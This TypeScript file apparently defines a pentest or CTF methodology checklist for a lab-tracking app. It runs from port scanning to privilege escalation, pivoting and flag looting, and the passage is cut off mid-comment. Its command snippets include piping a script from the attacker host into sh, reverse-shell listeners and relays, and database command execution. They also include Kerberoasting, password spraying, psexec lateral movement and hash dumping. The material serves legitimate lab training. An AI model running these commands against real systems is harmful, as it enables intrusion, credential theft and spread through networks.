import { MethodologyPhase, ServiceBranchType } from '../types/checklist';
import { Machine } from '../types';

export interface ServiceBranchDefinition {
  type: ServiceBranchType;
  name: string;
  defaultPorts: number[];
  description: string;
}

export const SERVICE_BRANCHES: ServiceBranchDefinition[] = [
  {
    type: 'web',
    name: 'Branch A: HTTP / HTTPS / Web Apps',
    defaultPorts: [80, 443, 8000, 8080, 8443, 8888, 3000, 5000, 9000],
    description: 'Web servers, APIs, reverse proxies, and CMS platforms.',
  },
  {
    type: 'file_sharing',
    name: 'Branch B: File Sharing & Infra (SMB, FTP, NFS, RPC)',
    defaultPorts: [21, 135, 139, 445, 2049],
    description: 'Network shares, anonymous access, and RPC directory enumeration.',
  },
  {
    type: 'remote_access',
    name: 'Branch C: Remote Access (SSH, RDP, WinRM, VNC)',
    defaultPorts: [22, 3389, 5985, 5986, 5900],
    description: 'Administrative command interfaces and remote desktop services.',
  },
  {
    type: 'database',
    name: 'Branch D: Database Engines',
    defaultPorts: [1433, 1521, 3306, 5432, 6379, 27017],
    description: 'Relational & NoSQL database management systems.',
  },
  {
    type: 'network_mgmt',
    name: 'Branch E: Network Mgmt & Discovery (DNS, SNMP, LDAP)',
    defaultPorts: [53, 161, 389, 636, 88],
    description: 'Name resolution, network monitoring, and directory service endpoints.',
  },
  {
    type: 'linux_privesc',
    name: 'Branch F: Linux Privilege Escalation Playbook',
    defaultPorts: [],
    description: 'SUID, sudo rights, capabilities, cron, and kernel vectors on Linux.',
  },
  {
    type: 'windows_privesc',
    name: 'Branch G: Windows & Active Directory PrivEsc Playbook',
    defaultPorts: [],
    description: 'Token impersonation, services, DPAPI, and Kerberos abuse.',
  },
];

export const MASTER_METHODOLOGY_FRAMEWORK: MethodologyPhase[] = [
  // =================== PHASE 01 ===================
  {
    phaseNumber: 1,
    id: 'phase-01-surface-mapping',
    title: 'Phase 01: Host Discovery & Surface Mapping',
    subtitle: 'Reconnaissance & Port Sweep',
    description: 'Scan the target host across TCP and UDP ports, detect open services, and fingerprint the underlying operating system.',
    subcategories: [
      {
        id: 'surface-port-scanning',
        title: 'Port Scanning & Host Discovery',
        serviceBranch: 'universal',
        items: [
          {
            id: 'p01-fast-syn',
            title: 'Fast SYN Scan (Top 1000 TCP Ports)',
            commandSnippets: [
              'sudo nmap -sS -sC -sV -Pn --min-rate 2000 -oN nmap_quick.txt {TARGET_IP}',
            ],
            description: 'Quick sweep of common TCP ports with default scripts and service versions.',
          },
          {
            id: 'p01-full-tcp',
            title: 'Full 65,535 TCP Exhaustive Port Sweep',
            commandSnippets: [
              'nmap -p- -sC -sV -Pn --min-rate 3000 -oA nmap_full {TARGET_IP}',
            ],
            description: 'Ensure no non-standard or high-numbered services (e.g. 8080, 8443, 9001) are missed.',
          },
          {
            id: 'p01-udp-top',
            title: 'Top UDP Service Discovery Scan',
            commandSnippets: [
              'sudo nmap -sU --top-ports 100 -Pn --open -oN nmap_udp.txt {TARGET_IP}',
            ],
            description: 'Probe high-value UDP targets including SNMP, DNS, TFTP, and NTP.',
          },
          {
            id: 'p01-os-fingerprint',
            title: 'OS Fingerprinting & TCP/IP Stack Analysis',
            commandSnippets: [
              'sudo nmap -O --osscan-guess {TARGET_IP}',
            ],
            description: 'Determine exact kernel/OS flavor (Linux distro, Windows build, BSD).',
          },
        ],
      },
    ],
  },

  // =================== PHASE 02 ===================
  {
    phaseNumber: 2,
    id: 'phase-02-service-enumeration',
    title: 'Phase 02: Protocol & Service Enumeration',
    subtitle: 'Deep Non-Exploitative Service Inspection',
    description: 'Deeply inspect every discovered service without active exploitation, identifying versions, endpoints, and misconfigurations.',
    subcategories: [
      // Universal Service Enum
      {
        id: 'p02-universal-matrix',
        title: 'Universal Service Version Matrix',
        serviceBranch: 'universal',
        items: [
          {
            id: 'p02-banner-grab',
            title: 'Banner Grabbing & Service Response Check',
            commandSnippets: [
              'nmap -sV --version-all -p- --open {TARGET_IP}',
              'curl -sI http://{TARGET_IP}/',
            ],
            description: 'Read raw banners on all open ports to identify unmasked daemons.',
          },
          {
            id: 'p02-nse-scripts',
            title: 'Nmap Safe NSE Service-Specific Scripts',
            commandSnippets: [
              'ports=$(grep -oE \'^[0-9]+/tcp +open\' nmap_full.nmap | cut -d/ -f1 | paste -sd,); nmap -sV --script "safe and discovery" -p "$ports" {TARGET_IP}',
            ],
            description: 'Gather verbose capabilities without triggering active exploits.',
          },
        ],
      },

      // Branch A: Web
      {
        id: 'p02-branch-web',
        title: 'Branch A: HTTP / HTTPS Web Surface Inspection',
        serviceBranch: 'web',
        requiredPorts: [80, 443, 8000, 8080, 8443, 8888, 3000, 5000],
        items: [
          {
            id: 'p02-web-tech-stack',
            title: 'Technology Stack Fingerprinting (WhatWeb, Wappalyzer)',
            commandSnippets: [
              'whatweb -a 3 http://{TARGET_IP}/',
            ],
            description: 'Detect web server, CMS, programming framework (PHP, Node, Django), and proxy headers.',
          },
          {
            id: 'p02-web-metadata-source',
            title: 'Source Code, Comments & Metadata Inspection',
            commandSnippets: [
              'curl -s http://{TARGET_IP}/ | grep -iE "<!--|todo|debug|api|password"',
            ],
            description: 'Check HTML comments, developer notes, /robots.txt, /sitemap.xml, and exposed .git/.env.',
          },
          {
            id: 'p02-web-vhosts',
            title: 'Virtual Host & Subdomain Enumeration',
            commandSnippets: [
              'ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://{TARGET_IP}/ -H "Host: FUZZ.{DOMAIN}" -mc 200,301,302,403 -ac',
            ],
            description: 'Discover hidden virtual hosts routed on the same IP.',
          },
          {
            id: 'p02-web-dir-fuzz',
            title: 'Recursive Directory & Endpoint Fuzzing',
            commandSnippets: [
              'ffuf -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -u http://{TARGET_IP}/FUZZ -e .php,.txt,.bak,.json,.sh -ac',
            ],
            description: 'Identify hidden administrative panels, upload directories, API routes, and backups.',
          },
          {
            id: 'p02-web-api-routes',
            title: 'API & Modern Framework Assessment (REST/GraphQL)',
            commandSnippets: [
              'curl -s -X POST http://{TARGET_IP}/graphql -H "Content-Type: application/json" -d \'{"query": "{__schema{types{name}}}"}\'',
            ],
            description: 'Test for GraphQL introspection or OpenAPI / Swagger endpoints at /api, /swagger, /docs.',
          },
          {
            id: 'p02-web-robots',
            title: 'robots.txt, sitemap & Exposed .git',
            commandSnippets: [
              'curl -s http://{TARGET_IP}/robots.txt',
              'curl -s http://{TARGET_IP}/sitemap.xml',
              'curl -s -o /dev/null -w \'%{http_code}\\n\' http://{TARGET_IP}/.git/HEAD',
              'git-dumper http://{TARGET_IP}/.git/ ./git-dump',
            ],
            description: 'Read the files that list hidden paths, and check whether the site serves its .git folder. A 200 for .git/HEAD means you can download the source.',
          },
        ],
      },

      // Branch B: File Sharing
      {
        id: 'p02-branch-file-sharing',
        title: 'Branch B: File Sharing & Infrastructure (SMB, FTP, NFS, RPC)',
        serviceBranch: 'file_sharing',
        requiredPorts: [21, 135, 139, 445, 2049],
        items: [
          {
            id: 'p02-ftp-anonymous',
            title: 'FTP Anonymous Login & File Retrieval',
            commandSnippets: [
              'nxc ftp {TARGET_IP} -u anonymous -p \'\'',
              'wget -m ftp://anonymous:anonymous@{TARGET_IP}/',
            ],
            description: 'Check if anonymous FTP login is allowed and download all readable files.',
          },
          {
            id: 'p02-smb-shares',
            title: 'SMB NULL / Guest Session & Share Permissions',
            commandSnippets: [
              'nxc smb {TARGET_IP} -u \'\' -p \'\' --shares',
              'nxc smb {TARGET_IP} -u guest -p \'\' --shares',
              'smbclient -N -L //{TARGET_IP}/',
            ],
            description: 'Verify read/write permissions on public, IPC$, and hidden shares.',
          },
          {
            id: 'p02-nfs-exports',
            title: 'NFS Public Export Mounts Inspection',
            commandSnippets: [
              'showmount -e {TARGET_IP}',
            ],
            description: 'Check for NFS exports mountable without authentication or with no_root_squash.',
          },
          {
            id: 'p02-rpc-enum',
            title: 'RPC User & Group Domain Enumeration',
            commandSnippets: [
              'rpcclient -U "" -N {TARGET_IP} -c "enumdomusers; enumdomgroups"',
            ],
            description: 'Query users, groups, and domain info through unauthenticated MSRPC.',
          },
        ],
      },

      // Branch C: Remote Access
      {
        id: 'p02-branch-remote-access',
        title: 'Branch C: Remote Access & Administration (SSH, RDP, WinRM)',
        serviceBranch: 'remote_access',
        requiredPorts: [22, 3389, 5985, 5986, 5900],
        items: [
          {
            id: 'p02-ssh-banner',
            title: 'SSH Banner & Algorithm Audit',
            commandSnippets: [
              'nc -nv {TARGET_IP} 22',
              'nmap -p 22 --script ssh2-enum-algos,ssh-auth-methods {TARGET_IP}',
            ],
            description: 'Check exact OpenSSH version for known vulnerabilities or weak auth methods.',
          },
          {
            id: 'p02-rdp-winrm-status',
            title: 'RDP / WinRM Service Handshake Inspection',
            commandSnippets: [
              'nxc winrm {TARGET_IP}',
              'nxc rdp {TARGET_IP}',
            ],
            description: 'Verify WinRM authentication status and RDP NLA encryption settings.',
          },
        ],
      },

      // Branch D: Databases
      {
        id: 'p02-branch-databases',
        title: 'Branch D: Database Engine Enumeration',
        serviceBranch: 'database',
        requiredPorts: [1433, 1521, 3306, 5432, 6379, 27017],
        items: [
          {
            id: 'p02-db-default-accounts',
            title: 'Database Default Credentials Check (sa, root, postgres)',
            commandSnippets: [
              'nxc mssql {TARGET_IP} -u sa -p \'\' --local-auth',
              'mysql -h {TARGET_IP} -u root -p',
              'psql -h {TARGET_IP} -U postgres',
            ],
            description: 'Test blank or default administrative passwords on exposed database ports.',
          },
          {
            id: 'p02-redis-unauth',
            title: 'Redis / MongoDB Unauthenticated Access',
            commandSnippets: [
              'redis-cli -h {TARGET_IP} info',
              'mongosh --host {TARGET_IP} --eval \'db.adminCommand({listDatabases: 1})\'',
            ],
            description: 'Verify unauthenticated database commands, key inspection, or rogue module injection.',
          },
        ],
      },

      // Branch E: Network Management
      {
        id: 'p02-branch-net-mgmt',
        title: 'Branch E: Network Management & Discovery (DNS, SNMP, LDAP)',
        serviceBranch: 'network_mgmt',
        requiredPorts: [53, 161, 389, 636, 88],
        items: [
          {
            id: 'p02-dns-zone-transfer',
            title: 'DNS Zone Transfer (AXFR) Test',
            commandSnippets: [
              'dig axfr @{TARGET_IP} {DOMAIN}',
            ],
            description: 'Attempt full zone transfer to extract all internal domain hostnames.',
          },
          {
            id: 'p02-snmp-walk',
            title: 'SNMP Community String Fuzzing & Walk',
            commandSnippets: [
              'onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt {TARGET_IP}',
              'snmpwalk -v2c -c public {TARGET_IP}',
            ],
            description: 'Expose system processes, network interfaces, and potential credentials in SNMP OIDs.',
          },
          {
            id: 'p02-ldap-anonymous',
            title: 'LDAP Anonymous Bind & Active Directory Recon',
            commandSnippets: [
              'ldapsearch -x -H ldap://{TARGET_IP} -s base namingcontexts',
            ],
            description: 'Extract Active Directory domain naming contexts without credentials.',
          },
        ],
      },
    ],
  },

  // =================== PHASE 03 ===================
  {
    phaseNumber: 3,
    id: 'phase-03-threat-modeling',
    title: 'Phase 03: Vulnerability Identification & Threat Modeling',
    subtitle: 'CVE Correlation & Attack Surface Mapping',
    description: 'Correlate identified versions against public CVE databases, test authentication mechanisms, and map out viable exploitation chains.',
    subcategories: [
      {
        id: 'p03-vulnerability-correlation',
        title: 'Vulnerability Analysis & Misconfiguration Checks',
        serviceBranch: 'universal',
        items: [
          {
            id: 'p03-cve-search',
            title: 'Public CVE & Exploit-DB Search',
            commandSnippets: [
              'searchsploit --nmap nmap_full.xml',
            ],
            description: 'Query local and remote exploit databases for published weaponized PoCs.',
          },
          {
            id: 'p03-default-creds',
            title: 'Default Credentials Verification on Management Consoles',
            commandSnippets: [],
            description: 'Check administrative dashboards, routers, Jenkins, Tomcat, and Webmin. Testing admin:admin, admin:password, root:root, etc.',
          },
          {
            id: 'p03-web-auth-session',
            title: 'Authentication & Session Analysis (JWT, IDOR, Cookies)',
            serviceBranch: 'web',
            commandSnippets: [],
            description: 'Examine authorization mechanisms for broken object-level access (IDOR) and weak tokens. Inspect Set-Cookie, test JWT algorithm none / weak secret key.',
          },
          {
            id: 'p03-smb-protocol-cves',
            title: 'Known SMB Flaws (MS17-010, SMBGhost, SambaCry)',
            serviceBranch: 'file_sharing',
            commandSnippets: [
              'nmap -p 445 --script smb-vuln-ms17-010 {TARGET_IP}',
            ],
            description: 'Verify presence of critical remote code execution vulnerabilities in SMB stack.',
          },
        ],
      },
    ],
  },

  // =================== PHASE 04 ===================
  {
    phaseNumber: 4,
    id: 'phase-04-initial-access',
    title: 'Phase 04: Foothold Execution & Initial Access',
    subtitle: 'Weaponization & Shell Acquisition',
    description: 'Deliver initial exploit payload, bypass security controls, and obtain a reliable remote command execution or reverse shell.',
    subcategories: [
      {
        id: 'p04-foothold-exploitation',
        title: 'Exploit Delivery & Reverse Shell Execution',
        serviceBranch: 'universal',
        items: [
          {
            id: 'p04-web-injection',
            title: 'Web Injections (SQLi, SSTI, LFI Wrappers, Cmd Injection)',
            serviceBranch: 'web',
            commandSnippets: [
              'sqlmap -u "http://{TARGET_IP}/view?id=1" --batch --dbs',
              'curl -s "http://{TARGET_IP}/?page=php://filter/convert.base64-encode/resource=config.php"',
            ],
            description: 'Exploit input validation flaws to retrieve database tables or read source code.',
          },
          {
            id: 'p04-web-upload-bypass',
            title: 'File Upload Filter Bypass (Webshell Delivery)',
            serviceBranch: 'web',
            commandSnippets: [],
            description: 'Bypass file upload restrictions to write interactive webshell to webroot. Upload .phtml, .php5, .phar, double extension or Content-Type spoofing.',
          },
          {
            id: 'p04-db-oob-exec',
            title: 'Command Execution Through a Database',
            serviceBranch: 'database',
            commandSnippets: [
              'impacket-mssqlclient {DOMAIN}/{USER}:\'{PASSWORD}\'@{TARGET_IP} -windows-auth',
              '# In the mssqlclient prompt:\nenable_xp_cmdshell\nxp_cmdshell whoami',
              'psql -h {TARGET_IP} -U postgres -c "CREATE TABLE zb(o text); COPY zb FROM PROGRAM \'id\'; SELECT * FROM zb;"',
            ],
            description: 'Leverage database administrative privileges to execute system commands.',
          },
          {
            id: 'p04-cred-access-remote',
            title: 'Credential Validation & Remote Shell Connect',
            serviceBranch: 'remote_access',
            commandSnippets: [
              'chmod 600 id_rsa && ssh -i id_rsa {USER}@{TARGET_IP}',
              'evil-winrm -i {TARGET_IP} -u {USER} -p \'{PASSWORD}\'',
            ],
            description: 'Establish authenticated command session using discovered credentials or SSH keys.',
          },
          {
            id: 'p04-catch-revshell',
            title: 'Listener Setup & Reverse Shell Catch',
            commandSnippets: [
              'nc -lvnp {LPORT}',
            ],
            description: 'Prepare attacker listener and trigger reverse TCP socket callback.',
          },
        ],
      },
    ],
  },

  // =================== PHASE 05 ===================
  {
    phaseNumber: 5,
    id: 'phase-05-shell-stabilization',
    title: 'Phase 05: Shell Stabilization & Context Triage',
    subtitle: 'Interactive TTY & Environment Audit',
    description: 'Upgrade the raw socket into a full interactive TTY terminal, assess current user permissions, and verify sandbox or container constraints.',
    subcategories: [
      {
        id: 'p05-stabilization-triage',
        title: 'TTY Upgrade & Environment Triage',
        serviceBranch: 'universal',
        items: [
          {
            id: 'p05-tty-upgrade',
            title: 'Interactive TTY Upgrade (Python PTY / stty raw -echo)',
            commandSnippets: [
              '# In the reverse shell on the target:\npython3 -c \'import pty; pty.spawn("/bin/bash")\'\n\n# Press Ctrl+Z, then on your machine:\nstty raw -echo; fg\n\n# Back in the target shell:\nexport TERM=xterm-256color',
            ],
            description: 'Enable tab-completion, clear screen, arrow keys, and Ctrl+C interrupt handling.',
          },
          {
            id: 'p05-identity-privs',
            title: 'Identity & Privilege Context Inspection',
            commandSnippets: [
              'id; sudo -n -l 2>/dev/null',
              'whoami /all',
            ],
            description: 'Confirm current UID/GID, security groups, and enabled privileges.',
          },
          {
            id: 'p05-container-check',
            title: 'Container & Sandbox Detection (Docker / LXC / WSL)',
            commandSnippets: [
              'ls -la /.dockerenv /run/.containerenv 2>/dev/null; grep -aE \'docker|lxc|kubepods\' /proc/1/cgroup; hostname',
            ],
            description: 'Verify whether access is restricted to a container environment requiring breakout.',
          },
          {
            id: 'p05-network-routing',
            title: 'Internal Network Interfaces & Routing Table',
            commandSnippets: [
              'ip a; ip route',
              'cmd /c "ipconfig /all & route print"',
            ],
            description: 'Detect secondary subnets, internal VLANs, and loopback adapters.',
          },
        ],
      },
    ],
  },

  // =================== PHASE 06 ===================
  {
    phaseNumber: 6,
    id: 'phase-06-internal-recon',
    title: 'Phase 06: Internal System & Network Reconnaissance',
    subtitle: 'Automated Enumeration & Artifact Discovery',
    description: 'Run automated internal audit scripts, search for unquoted paths, crontabs, internal sockets, and scavenge plain-text credentials.',
    subcategories: [
      {
        id: 'p06-internal-recon-checks',
        title: 'Local Discovery & Credential Hunting',
        serviceBranch: 'universal',
        items: [
          {
            id: 'p06-automated-script',
            title: 'Automated Enumeration Script Execution (LinPEAS / WinPEAS)',
            commandSnippets: [
              'curl -L http://{LHOST}:8000/linpeas.sh | sh',
              '.\\winPEASany.exe',
            ],
            description: 'Highlight high-probability privilege escalation vectors in color-coded audit output.',
          },
          {
            id: 'p06-internal-ports',
            title: 'Internal Loopback Services & Listening Sockets',
            commandSnippets: [
              'ss -tulpn | grep LISTEN',
              'netstat -ano | findstr LISTENING',
            ],
            description: 'Locate local-only HTTP services, internal databases, or debugging ports on 127.0.0.1.',
          },
          {
            id: 'p06-scheduled-tasks',
            title: 'Process Monitoring & Scheduled Jobs',
            commandSnippets: [
              'cat /etc/crontab; ls -la /etc/cron.* /var/spool/cron/crontabs 2>/dev/null',
              './pspy64 -pf -i 1000',
              'schtasks /query /fo LIST /v',
            ],
            description: 'Inspect recurring tasks running as root or administrative service accounts.',
          },
          {
            id: 'p06-credential-scavenge',
            title: 'Credential Scavenging in Configs, Backups & Histories',
            commandSnippets: [
              'grep -rniI \'password\' /var/www /opt /home 2>/dev/null | head -n 50',
              'cat ~/.bash_history',
              'findstr /si password *.config *.xml *.ini *.txt',
            ],
            description: 'Check web database credentials (wp-config.php, .env), bash history, and KeePass databases.',
          },
          {
            id: 'p06-pivot-discovery',
            title: 'Find Internal Networks & Hosts to Pivot To',
            commandSnippets: [
              'ip a; ip route; cat /etc/hosts',
              'cmd /c "ipconfig /all & route print & arp -a"',
              'for i in $(seq 1 254); do (ping -c1 -W1 172.16.1.$i >/dev/null && echo 172.16.1.$i >> hosts.txt) & done; wait; cat hosts.txt',
            ],
            description: 'Look for a second network interface, then sweep that network for live hosts. Replace 172.16.1 with the network you see in the interface list; live hosts land in hosts.txt on the target; copy it to your machine (or paste the IPs into a local hosts.txt) before Phase 07.',
          },
        ],
      },
    ],
  },

  // =================== PHASE 07 ===================
  {
    phaseNumber: 7,
    id: 'phase-07-privilege-escalation',
    title: 'Phase 07: Privilege Escalation & Lateral Movement',
    subtitle: 'Gaining Root / SYSTEM Privileges',
    description: 'Exploit system misconfigurations, abuse Active Directory access rights, or escalate privileges to achieve full administrative control.',
    subcategories: [
      // Branch F: Linux PrivEsc
      {
        id: 'p07-branch-linux-privesc',
        title: 'Branch F: Linux Privilege Escalation Playbook',
        serviceBranch: 'linux_privesc',
        requiredOs: ['Linux', 'BSD', 'Android'],
        items: [
          {
            id: 'p07-linux-sudo',
            title: 'Sudo Capabilities & Permissions Check (sudo -l)',
            commandSnippets: [
              'sudo -l',
            ],
            description: 'Check binaries allowed to run as root with or without password; cross-reference GTFOBins.',
          },
          {
            id: 'p07-linux-suid',
            title: 'SUID / SGID Binary Discovery & GTFOBins Exploitation',
            commandSnippets: [
              'find / -perm -4000 -type f -exec ls -la {} 2>/dev/null \\;',
            ],
            description: 'Search for binaries running with root effective UID.',
          },
          {
            id: 'p07-linux-capabilities',
            title: 'Linux Binary Capabilities (getcap)',
            commandSnippets: [
              'getcap -r / 2>/dev/null',
            ],
            description: 'Audit dangerous capabilities like cap_setuid, cap_dac_read_search, or cap_sys_admin.',
          },
          {
            id: 'p07-linux-cron-abuse',
            title: 'Writable Cron Script or Wildcard Injection Abuse',
            commandSnippets: [
              'cat /etc/crontab; ls -la /etc/cron.d',
              './pspy64 -pf -i 1000',
            ],
            description: 'Hijack cron scripts or exploit tar/rsync wildcard command execution.',
          },
          {
            id: 'p07-linux-sensitive-files',
            title: 'Writable Sensitive Files (/etc/passwd, /etc/shadow)',
            commandSnippets: [
              'ls -l /etc/passwd /etc/shadow /etc/sudoers',
            ],
            description: 'Write a new root user entry with custom crypted password hash if /etc/passwd is writable.',
          },
          {
            id: 'p07-linux-kernel',
            title: 'Kernel Exploitation (PwnKit, DirtyPipe) [Verified Option]',
            commandSnippets: [
              'uname -a; cat /etc/os-release',
              'pkexec --version',
            ],
            description: 'Cross-reference kernel release against stable local privilege escalation exploits.',
          },
        ],
      },

      // Branch G: Windows & AD PrivEsc
      {
        id: 'p07-branch-windows-privesc',
        title: 'Branch G: Windows & Active Directory PrivEsc Playbook',
        serviceBranch: 'windows_privesc',
        requiredOs: ['Windows'],
        items: [
          {
            id: 'p07-win-tokens',
            title: 'Token Privileges Abuse (SeImpersonate, SeBackupPrivilege)',
            commandSnippets: [
              'whoami /priv',
              '.\\GodPotato-NET4.exe -cmd "cmd /c whoami"',
            ],
            description: 'Abuse impersonation privileges via PrintSpoofer, GodPotato, or JuicyPotato.',
          },
          {
            id: 'p07-win-stored-creds',
            title: 'Stored Credentials, DPAPI & Registry AutoLogon',
            commandSnippets: [
              'cmdkey /list',
              'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon"',
            ],
            description: 'Extract saved RDP credentials, RunAs records, or plaintext autologon passwords.',
          },
          {
            id: 'p07-win-services',
            title: 'Service Exploitation (Unquoted Paths, Weak ACLs)',
            commandSnippets: [
              'wmic service get name,pathname,startmode | findstr /i "Auto" | findstr /i /v "C:\\Windows\\\\" | findstr /i /v """',
              'Get-CimInstance Win32_Service | Where-Object { $_.StartMode -eq \'Auto\' -and $_.PathName -notmatch \'^"\' -and $_.PathName -match \' \' -and $_.PathName -notmatch \'^C:\\\\Windows\' } | Select-Object Name,PathName',
            ],
            description: 'Replace writable binary paths or hijack unquoted executable spaces.',
          },
          {
            id: 'p07-ad-kerberoasting',
            title: 'Active Directory Kerberoasting & AS-REP Roasting',
            commandSnippets: [
              'impacket-GetUserSPNs {DOMAIN}/{USER}:\'{PASSWORD}\' -dc-ip {DC_IP} -request -outputfile kerberoast.hashes',
              'impacket-GetNPUsers {DOMAIN}/ -usersfile users.txt -dc-ip {DC_IP} -format hashcat -outputfile asrep.hashes',
            ],
            description: 'Request service ticket TGS hashes and crack offline with hashcat.',
          },
          {
            id: 'p07-ad-bloodhound',
            title: 'BloodHound Path Exploration & Attack Chains',
            commandSnippets: [
              '.\\SharpHound.exe -c All --zipfilename loot.zip',
              'bloodhound-python -u {USER} -p \'{PASSWORD}\' -d {DOMAIN} -ns {DC_IP} -c All --zip',
            ],
            description: 'Collect domain graph and uncover shortest path to Domain Admins or DCSync rights.',
          },
          {
            id: 'p07-ad-user-enum',
            title: 'Domain Users Without Credentials (from Kali)',
            commandSnippets: [
              'nxc smb {DC_IP} -u \'\' -p \'\' --users',
              'kerbrute userenum -d {DOMAIN} --dc {DC_IP} /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt',
            ],
            description: 'Build a user list before you have a password: anonymous SMB/RPC sometimes lists users, and Kerberos tells valid from invalid names. Save the names to users.txt for AS-REP roasting and spraying.',
          },
          {
            id: 'p07-ad-password-spray',
            title: 'Password Spray Against the Domain',
            commandSnippets: [
              'nxc smb {DC_IP} -u {USER} -p \'{PASSWORD}\' --pass-pol',
              'nxc smb {DC_IP} -u users.txt -p \'{PASSWORD}\' --continue-on-success',
            ],
            description: 'Check the lockout threshold first, then try one password against every user in users.txt. Stay under the threshold.',
          },
          {
            id: 'p07-ad-cred-enum',
            title: 'Enumerate the Domain With One Valid Account (from Kali)',
            commandSnippets: [
              'nxc smb {DC_IP} -u {USER} -p \'{PASSWORD}\' --users --shares',
              'nxc ldap {DC_IP} -u {USER} -p \'{PASSWORD}\' --asreproast asrep.hashes',
              'certipy find -u {USER}@{DOMAIN} -p \'{PASSWORD}\' -dc-ip {DC_IP} -vulnerable -stdout',
            ],
            description: 'Any domain account can read most of the directory. List users and shares, grab AS-REP hashes and look for vulnerable certificate templates.',
          },
          {
            id: 'p07-lateral-cred-reuse',
            title: 'Lateral Movement: Reuse Credentials Across Hosts',
            commandSnippets: [
              'nxc smb hosts.txt -u {USER} -p \'{PASSWORD}\' --continue-on-success',
              'nxc winrm hosts.txt -u {USER} -p \'{PASSWORD}\' --continue-on-success',
              'impacket-psexec {DOMAIN}/{USER}:\'{PASSWORD}\'@{TARGET_IP}',
            ],
            description: 'Try every credential you found against every host in hosts.txt. Pwn3d! means admin; then get a shell with evil-winrm or impacket-psexec. Add --local-auth for local accounts.',
          },
        ],
      },

      // Pivoting
      {
        id: 'p07-pivoting',
        title: 'Pivoting Into Internal Networks',
        serviceBranch: 'universal',
        items: [
          {
            id: 'p07-pivot-ligolo',
            title: 'Tunnel Into the Internal Network (ligolo-ng)',
            commandSnippets: [
              'sudo ./proxy -selfcert -laddr 0.0.0.0:11601',
              './agent -connect {LHOST}:11601 -ignore-cert',
              '# In the proxy console:\nsession\ninterface_create --name ligolo\ninterface_add_route --name ligolo --route 172.16.1.0/24\ntunnel_start --tun ligolo',
            ],
            description: 'Routes the whole internal network through the pivot host so nmap and other tools work without proxychains. Run the proxy on your machine, the agent on the pivot (agent.exe on Windows), then set up the route in the proxy console. Use the network found in Phase 06. Commands are for ligolo-ng v0.6 or newer.',
          },
          {
            id: 'p07-pivot-chisel',
            title: 'SOCKS Proxy Through the Pivot (Chisel + proxychains)',
            commandSnippets: [
              './chisel server -p 8001 --reverse',
              './chisel client {LHOST}:8001 R:socks',
              'proxychains4 -q nmap -sT -Pn -n --top-ports 100 -iL hosts.txt',
            ],
            description: 'When you cannot run ligolo-ng: Chisel opens a SOCKS proxy on your machine at 127.0.0.1:1080. In /etc/proxychains4.conf, replace the default `socks4 127.0.0.1 9050` line with `socks5 127.0.0.1 1080`, then put proxychains4 -q in front of TCP tools. Only full TCP connect scans work through it.',
          },
          {
            id: 'p07-pivot-catch-shells',
            title: 'Catch Reverse Shells From Deeper Hosts',
            commandSnippets: [
              '# In the ligolo proxy console:\nlistener_add --addr 0.0.0.0:{LPORT} --to 127.0.0.1:{LPORT} --tcp',
              'socat TCP-LISTEN:{LPORT},fork,reuseaddr TCP:{LHOST}:{LPORT}',
            ],
            description: 'An internal host usually cannot reach you directly. Point its reverse shell at the pivot\'s internal IP on your listener port; the ligolo listener (or the socat relay, run on the pivot) passes it back to your nc listener.',
          },
        ],
      },
    ],
  },

  // =================== PHASE 08 ===================
  {
    phaseNumber: 8,
    id: 'phase-08-post-exploitation',
    title: 'Phase 08: Post-Exploitation, Flag Vault & Artifact Collection',
    subtitle: 'Root Looting & Documentation',
    description: 'Retrieve user and root flags, dump master password databases for credential reuse, clean all temporary files, and compile final writeup documentation.',
    subcategories: [
      {
        id: 'p08-loot-and-flags',
        title: 'Flag Looting & Evidence Archival',
        serviceBranch: 'universal',
        items: [
          {
            id: 'p08-extract-flags',
            title: 'Extract User Flag & Root/SYSTEM Flag',
            commandSnippets: [
              'cat /home/*/user.txt /root/root.txt',
              'Get-ChildItem C:\\Users\\*\\Desktop\\*.txt | Get-Content',
            ],
            description: 'Safely retrieve flags and copy directly into ZeroBox Flags Vault.',
          },
          {
            id: 'p08-dump-hashes',
            title: 'Credential & Hashdump Extraction (NTDS.dit / shadow)',
            commandSnippets: [
              'impacket-secretsdump {DOMAIN}/{USER}:\'{PASSWORD}\'@{TARGET_IP}',
              'cat /etc/shadow',
            ],
            description: 'Extract password hashes for offline password recovery or credential stuffing in lab network.',
          },
          {
            id: 'p08-clean-artifacts',
            title: 'Cleanup Temporary Payloads & Tools',
            commandSnippets: [
              'rm -f /tmp/linpeas.sh /tmp/shell.elf',
              'del C:\\Windows\\Temp\\winPEASany.exe',
            ],
            description: 'Remove uploaded exploitation binaries and restore original system state.',
          },
          {
            id: 'p08-writeup-sync',
            title: 'Document Full Kill-Chain in Writeup Studio',
            commandSnippets: [],
            description: 'Ensure all vulnerabilities, PoCs, and remediation suggestions are thoroughly preserved. Export checklist to Markdown and sync with Obsidian vault.',
          },
        ],
      },
    ],
  },
];

/**
 * Items added in December 2026. For a machine that is already finished (root / completed) the
 * unchecked ones are left out of progress and "next up", so adding items never lowers its progress.
 */
export const CHECKLIST_ITEMS_ADDED_2026_12: ReadonlySet<string> = new Set([
  'p02-web-robots',
  'p06-pivot-discovery',
  'p07-pivot-ligolo',
  'p07-pivot-chisel',
  'p07-pivot-catch-shells',
  'p07-ad-user-enum',
  'p07-ad-password-spray',
  'p07-ad-cred-enum',
  'p07-lateral-cred-reuse',
]);

/**
 * Whether a service branch applies to a machine. Used for subcategories and for single items
 * that carry their own `serviceBranch`.
 * @param requiredPorts ports that make a port-based branch apply; undefined or empty means it applies.
 */
function branchApplies(
  branch: ServiceBranchType | undefined,
  requiredPorts: number[] | undefined,
  isLinux: boolean,
  isWindows: boolean,
  portsSet: Set<number>
): boolean {
  // Universal always applies
  if (!branch || branch === 'universal') {
    return true;
  }

  // OS-specific checks
  if (branch === 'linux_privesc') {
    return isLinux;
  }
  if (branch === 'windows_privesc') {
    return isWindows;
  }

  // Port-specific branches: apply if ANY required port is open OR if no ports defined yet (show all as potential)
  if (portsSet.size === 0) {
    // If user hasn't added ports yet, show all branches so they can see full methodology
    return true;
  }

  if (requiredPorts && requiredPorts.length > 0) {
    return requiredPorts.some((p) => portsSet.has(p));
  }

  return true;
}

/**
